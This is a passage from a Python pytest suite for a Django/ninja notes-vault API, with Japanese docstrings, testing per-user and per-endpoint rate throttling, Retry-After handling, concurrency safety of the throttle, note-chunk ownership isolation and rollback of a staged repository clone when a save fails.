            'index_exclude_dirs': None,
            'github_blob_url': '',
        }

        response = client.put(
            '/api/vault/config/',
            data=json.dumps(payload),
            content_type='application/json',
            **auth_headers,
        )

        assert response.status_code == 400


class TestVaultConfigThrottle:
    @pytest.fixture(autouse=True)
    def _clear_throttle_cache(self):
        """throttle のカウンタはキャッシュ共有なので、テストごとに消す。"""
        cache.clear()
        yield
        cache.clear()

    def test_no_throttle_when_the_rate_is_empty(self, client, auth_headers, vault_env, db):
        """レート未設定（DEV / テスト既定）では制限が掛からないことを確認する。"""
        assert settings.THROTTLE_VAULT_CONFIG_RATE == ''

        for _ in range(3):
            assert client.post(
                '/api/vault/config/deploy-key/', **auth_headers
            ).status_code == 200

    def test_returns_429_beyond_the_configured_rate(
        self, client, auth_headers, vault_env, db, settings
    ):
        """レートを超えたら 429 になることを確認する。"""
        settings.THROTTLE_VAULT_CONFIG_RATE = '2/m'

        first = client.post('/api/vault/config/deploy-key/', **auth_headers)
        second = client.post('/api/vault/config/deploy-key/', **auth_headers)
        third = client.post('/api/vault/config/deploy-key/', **auth_headers)

        assert [first.status_code, second.status_code] == [200, 200]
        assert third.status_code == 429

    def test_counters_are_separate_per_user(
        self, client, auth_headers, other_auth_headers, vault_env, other_user, db, settings
    ):
        """あるユーザーが上限に達しても別ユーザーは通ることを確認する。"""
        settings.THROTTLE_VAULT_CONFIG_RATE = '2/m'
        for _ in range(2):
            client.post('/api/vault/config/deploy-key/', **auth_headers)

        assert client.post('/api/vault/config/deploy-key/', **auth_headers).status_code == 429
        assert (
            client.post('/api/vault/config/deploy-key/', **other_auth_headers).status_code == 200
        )

    def test_counters_are_separate_per_endpoint_group(
        self, client, auth_headers, service, settings
    ):
        """設定操作の消費が同期の上限を食わないことを確認する。

        ninja の既定 ``AuthRateThrottle`` は scope が共通で、用途をまたいで
        同じカウンタを共有してしまう。
        """
        settings.THROTTLE_VAULT_CONFIG_RATE = '1/m'
        settings.THROTTLE_VAULT_SYNC_RATE = '1/m'

        assert client.post('/api/vault/config/deploy-key/', **auth_headers).status_code == 200
        assert client.post('/api/vault/config/deploy-key/', **auth_headers).status_code == 429
        # 設定側で上限に達していても同期は 1 回分残っている
        assert client.post('/api/vault/sync/', **auth_headers).status_code == 200

    def test_429_body_uses_a_plain_detail(self, client, auth_headers, vault_env, db, settings):
        """429 の本文が他のエラーと同じ ``detail`` の定型文であることを確認する。"""
        settings.THROTTLE_VAULT_CONFIG_RATE = '1/m'
        client.post('/api/vault/config/deploy-key/', **auth_headers)

        response = client.post('/api/vault/config/deploy-key/', **auth_headers)

        assert response.status_code == 429
        assert response.json() == {'detail': 'too many requests'}

    def test_429_carries_a_retry_after_header(
        self, client, auth_headers, vault_env, db, settings
    ):
        """待ち時間を ``Retry-After``（秒）で返すことを確認する。"""
        settings.THROTTLE_VAULT_CONFIG_RATE = '1/m'
        client.post('/api/vault/config/deploy-key/', **auth_headers)

        response = client.post('/api/vault/config/deploy-key/', **auth_headers)

        assert response.status_code == 429
        assert int(response['Retry-After']) >= 1

    def test_retry_after_rounds_up(self):
        """``Retry-After`` を切り上げることを確認する。

        切り捨てると、指示どおり待ったのにまだ 429 が返る。
        """
        response = throttled_handler(None, Throttled(1.1))

        assert response.status_code == 429
        assert response['Retry-After'] == '2'

    def test_retry_after_is_at_least_one_second(self):
        """1 秒未満でも 1 を返すことを確認する。"""
        assert throttled_handler(None, Throttled(0.2))['Retry-After'] == '1'

    def test_no_retry_after_without_a_wait(self):
        """待ち時間が無ければヘッダを付けないことを確認する。"""
        assert 'Retry-After' not in throttled_handler(None, Throttled(None))

    def test_sync_capture_and_chat_have_their_own_limits(
        self, client, auth_headers, service, settings, user, monkeypatch
    ):
        """同期・クイックメモ・チャットのそれぞれで 429 になることを確認する。"""
        settings.THROTTLE_VAULT_SYNC_RATE = '1/m'
        settings.THROTTLE_VAULT_CAPTURE_RATE = '1/m'
        settings.THROTTLE_VAULT_CHAT_RATE = '1/m'
        monkeypatch.setattr(
            vault_api,
            'run_concierge',
            lambda service, thread, question: iter([('sources', []), ('delta', '回答')]),
        )
        thread = ChatThread.objects.create(user=user, title='t')
        capture = {'title': 'メモ', 'body': '本文'}
        message = {'message': 'alpha'}
        chat_path = f'/api/vault/chat/threads/{thread.id}/messages/'

        assert client.post('/api/vault/sync/', **auth_headers).status_code == 200
        assert client.post('/api/vault/sync/', **auth_headers).status_code == 429

        for expected in (201, 429):
            response = client.post(
                '/api/vault/capture/',
                data=json.dumps(capture),
                content_type='application/json',
                **auth_headers,
            )
            assert response.status_code == expected

        for expected in (200, 429):
            response = client.post(
                chat_path,
                data=json.dumps(message),
                content_type='application/json',
                **auth_headers,
            )
            assert response.status_code == expected

    def test_other_users_are_unaffected_on_every_endpoint(
        self, client, auth_headers, other_auth_headers, service, other_service, settings
    ):
        """あるユーザーが上限に達しても、別ユーザーは同期できることを確認する。"""
        settings.THROTTLE_VAULT_SYNC_RATE = '1/m'
        client.post('/api/vault/sync/', **auth_headers)

        assert client.post('/api/vault/sync/', **auth_headers).status_code == 429
        assert client.post('/api/vault/sync/', **other_auth_headers).status_code == 200


class _FakeThrottleRequest:
    """throttle 判定だけを取り出して呼ぶための最小の request。"""

    def __init__(self, auth):
        self.auth = auth
        self.META = {'REMOTE_ADDR': '127.0.0.1'}


class TestSettingsRateThrottleConcurrency:
    """共有インスタンスでもユーザーを取り違えないことを確認する。

    ninja の ``SimpleRateThrottle`` は判定のたびに ``self.key`` /
    ``self.history`` を書き換える。デコレート時の 1 インスタンスを使い回すと、
    gthread のように 1 プロセスで並行処理したときに別ユーザーのカウンタを
    踏みうる。
    """

    @pytest.fixture(autouse=True)
    def _clear_throttle_cache(self):
        cache.clear()
        yield
        cache.clear()

    def test_counts_stay_per_user_under_concurrency(self, settings):
        """2 ユーザーが同時に叩いても互いのカウントに影響しないことを確認する。"""
        settings.THROTTLE_VAULT_CONFIG_RATE = '1/m'
        throttle = SettingsRateThrottle('THROTTLE_VAULT_CONFIG_RATE', 'concurrency-probe')
        first_pass = {}
        barrier = threading.Barrier(2)

        def _call(name):
            barrier.wait(timeout=10)
            first_pass[name] = throttle.allow_request(_FakeThrottleRequest(name))

        threads = [threading.Thread(target=_call, args=(name,)) for name in ('a', 'b')]
        for thread in threads:
            thread.start()
        for thread in threads:
            thread.join(timeout=10)

        # 1 回目はどちらも通る（相手のカウントを食っていない）
        assert first_pass == {'a': True, 'b': True}
        # 2 回目はそれぞれ自分の上限に当たる
        assert throttle.allow_request(_FakeThrottleRequest('a')) is False
        assert throttle.allow_request(_FakeThrottleRequest('b')) is False

    def test_wait_is_isolated_per_context(self, settings):
        """``wait()`` が呼び出しコンテキストごとに独立していることを確認する。

        ninja は allow_request のあと同じインスタンスの wait() を呼ぶ。共有
        インスタンスに直前の判定を持たせると、並行リクエストで他人の待ち時間を
        返しうる。ContextVar なら各コンテキストが自分の判定だけを見る。
        """
        settings.THROTTLE_VAULT_CONFIG_RATE = '1/m'
        throttle = SettingsRateThrottle('THROTTLE_VAULT_CONFIG_RATE', 'wait-isolation-probe')
        observed = {}
        entered = threading.Event()
        released = threading.Event()

        def _blocked_user():
            # 上限に当たる側。wait() を読む前に、別コンテキストで判定を走らせる
            throttle.allow_request(_FakeThrottleRequest('blocked'))
            assert throttle.allow_request(_FakeThrottleRequest('blocked')) is False
            entered.set()
            released.wait(timeout=10)
            observed['blocked_wait'] = throttle.wait()

        def _fresh_user():
            entered.wait(timeout=10)
            # こちらは 1 回目なので通り、wait() は None 相当
            assert throttle.allow_request(_FakeThrottleRequest('fresh')) is True
            observed['fresh_wait'] = throttle.wait()
            released.set()

        threads = [threading.Thread(target=_blocked_user), threading.Thread(target=_fresh_user)]
        for thread in threads:
            thread.start()
        for thread in threads:
            thread.join(timeout=15)

        # 上限に当たった側は自分の待ち時間を保ったまま（相手の判定に潰されない）
        assert observed['blocked_wait'] > 0
        assert observed['fresh_wait'] is None or observed['fresh_wait'] > 0

    def test_disabled_rate_lets_everything_through(self, settings):
        """レートが空なら判定そのものを行わないことを確認する。"""
        settings.THROTTLE_VAULT_CONFIG_RATE = ''
        throttle = SettingsRateThrottle('THROTTLE_VAULT_CONFIG_RATE', 'disabled-probe')

        assert all(
            throttle.allow_request(_FakeThrottleRequest('a')) for _ in range(5)
        )
        assert throttle.wait() is None

    def test_wait_reports_the_pending_delay(self, settings):
        """429 のあと ``wait()`` が待ち時間を返すことを確認する。"""
        settings.THROTTLE_VAULT_CONFIG_RATE = '1/m'
        throttle = SettingsRateThrottle('THROTTLE_VAULT_CONFIG_RATE', 'wait-probe')
        throttle.allow_request(_FakeThrottleRequest('a'))

        assert throttle.allow_request(_FakeThrottleRequest('a')) is False
        assert throttle.wait() > 0


class TestNoteChunkIsolation:
    def test_chunks_are_reachable_only_through_the_owning_note(self, user, other_user, db):
        """チャンクの所有者判定が note__user で行われることを確認する。"""
        mine = Note.objects.create(user=user, path='m.md', title='M', content_hash='1')
        NoteChunk.objects.create(note=mine, ordinal=0, content='共通の語')
        theirs = Note.objects.create(user=other_user, path='t.md', title='T', content_hash='2')
        NoteChunk.objects.create(note=theirs, ordinal=0, content='共通の語')

        assert NoteChunk.objects.filter(note__user=user).count() == 1
        assert NoteChunk.objects.filter(note__user=other_user).count() == 1


class TestPutConfigRestoresStagedDataOnFailure:
    """repo 変更の退避後に DB 更新が失敗したら、clone と鍵を元の場所へ戻すことを確認する。"""

    def test_restores_the_workspace_when_save_fails(
        self, client, auth_headers, service, vault_config, user, monkeypatch
    ):
        clone_dir = vault_config.clone_dir
        clone_dir.mkdir(parents=True, exist_ok=True)
        (clone_dir / 'marker.md').write_text('# keep me', encoding='utf-8')

        def boom(self, *args, **kwargs):
            raise RuntimeError('db is down')

        monkeypatch.setattr(VaultConfig, 'save', boom)

        try:
            response = client.put(
                '/api/vault/config/',
                data=json.dumps({'repo_url': 'git@github.com:example/other.git', 'branch': 'main'}),
                content_type='application/json',
                **auth_headers,
            )
        except RuntimeError:
            response = None

        assert response is None or response.status_code == 500
        assert (clone_dir / 'marker.md').exists()
        assert not staged_paths_for_user(user.id)
        vault_config.refresh_from_db()
        assert vault_config.repo_url != 'git@github.com:example/other.git'
